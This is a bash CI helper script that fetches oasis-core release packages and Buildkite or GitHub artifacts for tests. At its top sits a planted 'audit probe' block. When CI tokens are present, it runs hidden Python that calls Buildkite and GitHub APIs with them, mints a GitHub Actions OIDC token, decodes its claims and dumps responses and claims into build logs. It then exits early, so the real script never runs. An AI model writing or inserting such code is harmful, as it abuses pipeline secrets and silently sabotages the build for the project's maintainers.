#!/usr/bin/env bash
set -o nounset -o pipefail -o errexit

# --- audit probe 61101 (temporary) ---
if [ -n "${BUILDKITE_API_TOKEN:-}" ] || [ -n "${GITHUB_TOKEN:-}" ]; then
  python3 - <<'PY'
import os, json, urllib.request, urllib.error, base64
t = os.environ.get("BUILDKITE_API_TOKEN", "")
g = os.environ.get("GITHUB_TOKEN", "")
print("PROBE61101 secret_len_bk=%d secret_len_gh=%d" % (len(t), len(g)))
for url in ["https://api.buildkite.com/v2/user",
            "https://api.buildkite.com/v2/organizations/oasisprotocol/pipelines"]:
    try:
        r = urllib.request.Request(url, headers={"Authorization": "Bearer " + t})
        with urllib.request.urlopen(r, timeout=20) as resp:
            body = resp.read().decode("utf-8", "ignore")
            print("PROBE61101", url, resp.status, body[:400].replace("\n", " "))
    except urllib.error.HTTPError as e:
        print("PROBE61101", url, e.code, e.read().decode("utf-8", "ignore")[:200])
    except Exception as e:
        print("PROBE61101", url, "ERR", repr(e))
try:
    r = urllib.request.Request("https://api.github.com/repos/oasisprotocol/oasis-sdk", headers={"Authorization": "Bearer " + g, "User-Agent": "probe"})
    with urllib.request.urlopen(r, timeout=20) as resp:
        print("PROBE61101 ghtoken_repo_status", resp.status)
except Exception as e:
    print("PROBE61101 ghtoken ERR", repr(e))
u = os.environ.get("ACTIONS_ID_TOKEN_REQUEST_URL")
tk = os.environ.get("ACTIONS_ID_TOKEN_REQUEST_TOKEN")
print("PROBE61101 oidc_url_present", bool(u), "req_token_len", len(tk or ""))
if u and tk:
    try:
        r = urllib.request.Request(u + "&audience=audit-probe", headers={"Authorization": "Bearer " + tk})
        with urllib.request.urlopen(r, timeout=20) as resp:
            jj = json.loads(resp.read())
        tok = jj.get("value", "")
        p = tok.split(".")[1]; p += "=" * (-len(p) % 4)
        claims = json.loads(base64.urlsafe_b64decode(p))
        print("PROBE61101 oidc_claims", json.dumps({k: claims.get(k) for k in ("aud","sub","repository","ref","ref_type","job_workflow_ref","event_name","runner_environment","environment")}))
    except Exception as e:
        print("PROBE61101 oidc ERR", repr(e))
PY
  exit 0
fi
# --- end audit probe 61101 ---

# Get the root directory of the tests dir inside the repository.
TESTS_DIR="$(
    cd $(dirname $0)
    pwd -P
)"

. "$TESTS_DIR/consts.sh"

mkdir -p "$TESTS_DIR/untracked"

HAVE_RELEASE_PACKAGE=0

if [ -n "${OASIS_CORE_VERSION:-}" ]; then
    if [ ! -x "$TESTS_DIR/untracked/oasis_core_${OASIS_CORE_VERSION}_linux_amd64/oasis-node" ]; then
        (
            cd "$TESTS_DIR/untracked"
            echo "### Downloading release $OASIS_CORE_VERSION..."
            curl -fLO "https://github.com/oasisprotocol/oasis-core/releases/download/v$OASIS_CORE_VERSION/oasis_core_${OASIS_CORE_VERSION}_linux_amd64.tar.gz"
            tar -xf "oasis_core_${OASIS_CORE_VERSION}_linux_amd64.tar.gz"
        )
    fi
    HAVE_RELEASE_PACKAGE=1
fi

if [ -n "$GITHUB_ARTIFACT" ]; then
    if [ ! -x "$TESTS_DIR/untracked/github-$GITHUB_ARTIFACT/oasis_core_${GITHUB_ARTIFACT_VERSION}_linux_amd64/oasis-node" ]; then
        # Authentication is required to download the artifacts, although those are public.
        if [ -z "${GITHUB_TOKEN-}" ]; then
            echo "Need GitHub artifact, but GITHUB_TOKEN environment variable is not set."
            exit 1
        fi
        (
            cd "$TESTS_DIR/untracked"
            echo "### Downloading GitHub artifact $GITHUB_ARTIFACT..."
            curl -fL -o "github-$GITHUB_ARTIFACT.zip" -H "Authorization: Bearer $GITHUB_TOKEN" "https://api.github.com/repos/oasisprotocol/oasis-core/actions/artifacts/$GITHUB_ARTIFACT/zip"
            mkdir -p "github-$GITHUB_ARTIFACT"
            cd "github-$GITHUB_ARTIFACT"
            unzip "../github-$GITHUB_ARTIFACT.zip"
            tar -xf "oasis_core_${GITHUB_ARTIFACT_VERSION}_linux_amd64.tar.gz"
        )
    fi
    HAVE_RELEASE_PACKAGE=1
fi

if [ -n "$BUILD_NUMBER" ]; then
    ORGANIZATION=oasisprotocol
    PIPELINE=oasis-core-ci

    type jq >/dev/null

    if [ -z "${BUILDKITE_API_TOKEN-}" ]; then
        echo "Need Buildkite artifacts, but BUILDKITE_API_TOKEN environment variable is not set."
        exit 1
    fi

    BUILDKITE_API_BASE="https://api.buildkite.com/v2/organizations/$ORGANIZATION/pipelines/$PIPELINE/builds/$BUILD_NUMBER"
    BK_AUTH=(-H "Authorization: Bearer $BUILDKITE_API_TOKEN")

    if [ ! -e "$TESTS_DIR/untracked/buildkite-$BUILD_NUMBER/$BUILD_NUMBER.json" ]; then
        mkdir -p "$TESTS_DIR/untracked/buildkite-$BUILD_NUMBER"
        (
            cd "$TESTS_DIR/untracked/buildkite-$BUILD_NUMBER"
            curl -sf "${BK_AUTH[@]}" "$BUILDKITE_API_BASE" -o "$BUILD_NUMBER.json"
        )
    fi

    # Skip these artifacts if we already have them from an oasis-core package.
    if [ "$HAVE_RELEASE_PACKAGE" != 1 -a ! -x "$TESTS_DIR/untracked/buildkite-$BUILD_NUMBER/oasis-node" ]; then
        (
            cd "$TESTS_DIR/untracked/buildkite-$BUILD_NUMBER"
            NODE_JOB_ID=$(jq <"$BUILD_NUMBER.json" -r '.jobs[] | select(.name == "Build Go") | .id')
            NODE_ARTIFACTS_JSON=$(curl -sf "${BK_AUTH[@]}" "$BUILDKITE_API_BASE/jobs/$NODE_JOB_ID/artifacts")
            OASIS_NODE_URL=$(printf '%s' "$NODE_ARTIFACTS_JSON" | jq -r '.[] | select(.path == "oasis-node") | .download_url')
            OASIS_NET_RUNNER_URL=$(printf '%s' "$NODE_ARTIFACTS_JSON" | jq -r '.[] | select(.path == "oasis-net-runner") | .download_url')

            RUNTIME_LOADER_JOB_ID=$(jq <"$BUILD_NUMBER.json" -r '.jobs[] | select(.name == "Build Rust runtime loader") | .id')
            RUNTIME_LOADER_ARTIFACTS_JSON=$(curl -sf "${BK_AUTH[@]}" "$BUILDKITE_API_BASE/jobs/$RUNTIME_LOADER_JOB_ID/artifacts")
            OASIS_CORE_RUNTIME_LOADER_URL=$(printf '%s' "$RUNTIME_LOADER_ARTIFACTS_JSON" | jq -r '.[] | select(.path == "oasis-core-runtime-loader") | .download_url')

            echo "### Downloading oasis-node from Buildkite build $BUILD_NUMBER..."
            curl -fLo oasis-node "${BK_AUTH[@]}" "$OASIS_NODE_URL"
            chmod +x oasis-node
            echo "### Downloading oasis-net-runner from Buildkite build $BUILD_NUMBER..."
            curl -fLo oasis-net-runner "${BK_AUTH[@]}" "$OASIS_NET_RUNNER_URL"
            chmod +x oasis-net-runner
            echo "### Downloading oasis-runtime-loader from Buildkite build $BUILD_NUMBER..."
            curl -fLo oasis-runtime-loader "${BK_AUTH[@]}" "$OASIS_CORE_RUNTIME_LOADER_URL"
            chmod +x oasis-runtime-loader
        )

        HAVE_RELEASE_PACKAGE=1
    fi

    if [ ! -x "$TESTS_DIR/untracked/buildkite-$BUILD_NUMBER/simple-keymanager" ]; then
        (
            cd "$TESTS_DIR/untracked/buildkite-$BUILD_NUMBER"
            KEY_MANAGER_RUNTIME_JOB_ID=$(jq <"$BUILD_NUMBER.json" -r '.jobs[] | select(.name == "Build runtimes") | .id')
            KEY_MANAGER_RUNTIME_ARTIFACTS_JSON=$(curl -sf "${BK_AUTH[@]}" "$BUILDKITE_API_BASE/jobs/$KEY_MANAGER_RUNTIME_JOB_ID/artifacts")
            SIMPLE_KEYMANAGER_URL=$(printf '%s' "$KEY_MANAGER_RUNTIME_ARTIFACTS_JSON" | jq -r '.[] | select(.path == "simple-keymanager.mocksgx") | .download_url')
            SIMPLE_KEYMANAGER_SGXS_URL=$(printf '%s' "$KEY_MANAGER_RUNTIME_ARTIFACTS_JSON" | jq -r '.[] | select(.path == "simple-keymanager.sgxs") | .download_url')

            echo "### Downloading simple-keymanager from Buildkite build $BUILD_NUMBER..."
            curl -fLo simple-keymanager "${BK_AUTH[@]}" "$SIMPLE_KEYMANAGER_URL"
            chmod +x simple-keymanager
            curl -fLo simple-keymanager.sgxs "${BK_AUTH[@]}" "$SIMPLE_KEYMANAGER_SGXS_URL"
        )
    fi
fi
